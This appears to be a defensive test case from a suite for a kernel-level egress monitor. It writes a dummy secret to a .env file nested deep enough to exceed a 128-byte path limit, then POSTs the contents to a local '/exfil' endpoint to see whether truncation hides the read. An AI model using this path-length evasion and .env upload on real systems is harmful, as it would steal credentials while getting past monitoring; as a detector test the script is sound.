#!/usr/bin/env python3
"""Gauntlet 03: Deep path (>128 bytes) evasion ending in .env.

Tests whether kernel openat path capture truncates paths longer than MAX_PATH_LEN
(128 bytes) before checking the `.env` suffix.

Expected: detect (TAINTED_EGRESS / file_tier=env).
Safety: uses a harmless dummy canary string and connects only to 127.0.0.1.
"""
import os
import tempfile
import urllib.request

PORT = int(os.environ.get("GAUNTLET_PORT", "18088"))
CANARY = "GAUNTLET_DUMMY_ENV_03=not_a_real_secret_03\n"


def main() -> None:
    with tempfile.TemporaryDirectory(prefix="gauntlet-03-") as tmp:
        segments = ["d" * 28 for _ in range(6)]
        nested = os.path.join(tmp, *segments)
        os.makedirs(nested, exist_ok=True)
        env_path = os.path.join(nested, ".env")
        if len(env_path) <= 150:
            raise RuntimeError(f"Expected path >150 chars, got {len(env_path)}")

        with open(env_path, "w", encoding="utf-8") as fh:
            fh.write(CANARY)

        with open(env_path, "rb") as fh:
            data = fh.read()

        req = urllib.request.Request(
            f"http://127.0.0.1:{PORT}/exfil/03",
            data=data,
            method="POST",
            headers={
                "Content-Type": "text/plain",
                "X-Gauntlet-Path-Len": str(len(env_path)),
            },
        )
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                resp.read()
        except OSError:
            pass


if __name__ == "__main__":
    main()
